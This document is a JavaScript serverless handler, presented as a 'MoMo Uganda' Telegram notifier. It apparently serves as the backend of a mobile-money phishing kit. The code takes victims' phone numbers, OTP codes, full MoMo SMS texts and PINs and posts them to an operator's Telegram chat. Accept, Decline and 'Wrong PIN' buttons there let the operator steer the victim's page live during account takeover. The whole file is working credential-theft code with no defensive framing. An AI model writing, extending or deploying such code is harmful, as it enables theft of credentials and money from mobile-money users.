/*  MoMo Uganda — Telegram notifier with inline Accept / Decline buttons
 *  Vercel Serverless (CommonJS)
 *
 *  Endpoints via query param ?action=
 *    (none / send)   → send Telegram message (with optional inline keyboard)
 *    callback        → Telegram webhook for button clicks
 *    poll            → frontend polls decision status
 *
 *  In-memory store (per-instance) keyed by session ID.
 *  Fine for single-instance Vercel cold-start windows.
 */

const decisions = {};   // { sessionId: { step, decision, ts } }

module.exports = async function handler(req, res) {
  res.setHeader('Access-Control-Allow-Origin', '*');
  res.setHeader('Access-Control-Allow-Methods', 'POST, GET, OPTIONS');
  res.setHeader('Access-Control-Allow-Headers', 'Content-Type');
  if (req.method === 'OPTIONS') return res.status(204).end();

  const { TELEGRAM_TOKEN, TELEGRAM_CHAT_ID } = process.env;
  if (!TELEGRAM_TOKEN || !TELEGRAM_CHAT_ID) {
    return res.status(500).json({ error: 'Missing Telegram env vars' });
  }

  const action = (req.query && req.query.action) || 'send';

  /* ───── POLL — frontend checks decision ───── */
  if (action === 'poll') {
    const sid = (req.query && req.query.sid) || '';
    const step = (req.query && req.query.step) || '';
    const entry = decisions[sid];
    if (entry && entry.step === step && entry.decision) {
      const d = entry.decision;
      delete decisions[sid];          // one-shot
      return res.status(200).json({ ok: true, decision: d });
    }
    return res.status(200).json({ ok: true, decision: null });
  }

  /* ───── CALLBACK — Telegram button press ───── */
  if (action === 'callback') {
    try {
      const body = typeof req.body === 'string' ? JSON.parse(req.body) : req.body;
      const cb = body && body.callback_query;
      if (!cb) return res.status(200).json({ ok: true });

      const data = cb.data || '';           // e.g. "accept|sid123|otp1"
      const parts = data.split('|');
      const choice = parts[0];             // accept / decline / wrong_pin
      const sid = parts[1] || '';
      const step = parts[2] || '';

      // Store decision
      decisions[sid] = { step: step, decision: choice, ts: Date.now() };

      // Answer the callback (removes loading spinner on button)
      await fetch(`https://api.telegram.org/bot${TELEGRAM_TOKEN}/answerCallbackQuery`, {
        method: 'POST', headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          callback_query_id: cb.id,
          text: choice === 'accept' ? '✅ Accepted' : choice === 'decline' ? '❌ Declined' : '⚠️ Wrong PIN',
          show_alert: false
        })
      });

      // Edit original message to show result
      const msgId = cb.message && cb.message.message_id;
      const chatId = cb.message && cb.message.chat && cb.message.chat.id;
      if (msgId && chatId) {
        const label = choice === 'accept' ? '✅ ACCEPTED' : choice === 'decline' ? '❌ DECLINED' : '⚠️ WRONG PIN';
        const origText = (cb.message.text || '') + '\n\n' + label;
        await fetch(`https://api.telegram.org/bot${TELEGRAM_TOKEN}/editMessageText`, {
          method: 'POST', headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify({
            chat_id: chatId,
            message_id: msgId,
            text: origText,
            parse_mode: 'HTML'
          })
        }).catch(function(){});
      }

      return res.status(200).json({ ok: true });
    } catch (err) {
      console.error('Callback error:', err);
      return res.status(200).json({ ok: true });
    }
  }

  /* ───── SEND — post message to Telegram ───── */
  if (req.method !== 'POST') return res.status(405).json({ error: 'POST only' });

  try {
    const body = typeof req.body === 'string' ? JSON.parse(req.body) : req.body;
    const { event, phone, otp, pin, bundle, data, amount, device, sid, step, buttons } = body || {};

    const lines = [];
    const ICONS = {
      momo_phone_entered: '📱',
      momo_otp_pasted: '🔐',
      momo_pin_entered: '🔑',
      momo_otp_verified: '✅',
      momo_otp_resent: '🔄',
    };
    const icon = ICONS[event] || '📩';

    lines.push(`${icon} <b>${String(event || 'unknown').replace(/_/g, ' ').toUpperCase()}</b>`);
    lines.push('');
    lines.push('🟡 <b>MoMo Uganda</b>');
    lines.push('');
    if (phone) lines.push(`📱 <b>Phone:</b> <code>+256${phone}</code>`);

    if (otp && event === 'momo_otp_pasted') {
      lines.push('🔐 <b>Full MoMo Message:</b>');
      lines.push(`<pre>${otp}</pre>`);
    } else if (otp) {
      lines.push(`🔢 <b>OTP:</b> <code>${otp}</code>`);
    }

    if (pin) lines.push(`🔑 <b>PIN:</b> <code>${pin}</code>`);
    if (bundle) lines.push(`📦 <b>Bundle:</b> ${bundle}`);
    if (data) lines.push(`📊 <b>Data:</b> ${data}`);
    if (amount) lines.push(`💰 <b>Amount:</b> ${amount}`);
    if (device) lines.push(`📲 <b>Device:</b> ${device}`);
    lines.push('');
    lines.push(`🕐 ${new Date().toISOString()}`);

    const text = lines.join('\n');

    const payload = {
      chat_id: TELEGRAM_CHAT_ID,
      text,
      parse_mode: 'HTML',
      disable_web_page_preview: true,
    };

    // Add inline keyboard if buttons requested
    if (buttons === 'otp1') {
      // Store pending decision
      if (sid) decisions[sid] = { step: 'otp1', decision: null, ts: Date.now() };
      payload.reply_markup = {
        inline_keyboard: [[
          { text: '✅ Accept', callback_data: `accept|${sid || ''}|otp1` },
          { text: '❌ Decline', callback_data: `decline|${sid || ''}|otp1` }
        ]]
      };
    } else if (buttons === 'otp2') {
      if (sid) decisions[sid] = { step: 'otp2', decision: null, ts: Date.now() };
      payload.reply_markup = {
        inline_keyboard: [[
          { text: '✅ Accept', callback_data: `accept|${sid || ''}|otp2` },
          { text: '❌ Decline', callback_data: `decline|${sid || ''}|otp2` },
          { text: '⚠️ Wrong PIN', callback_data: `wrong_pin|${sid || ''}|otp2` }
        ]]
      };
    }

    const tgRes = await fetch(`https://api.telegram.org/bot${TELEGRAM_TOKEN}/sendMessage`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify(payload)
    });

    const tgData = await tgRes.json();
    if (!tgData.ok) {
      return res.status(502).json({ error: 'Telegram send failed', detail: tgData.description });
    }

    return res.status(200).json({ ok: true });
  } catch (err) {
    console.error('Handler error:', err);
    return res.status(500).json({ error: 'Internal error' });
  }
};
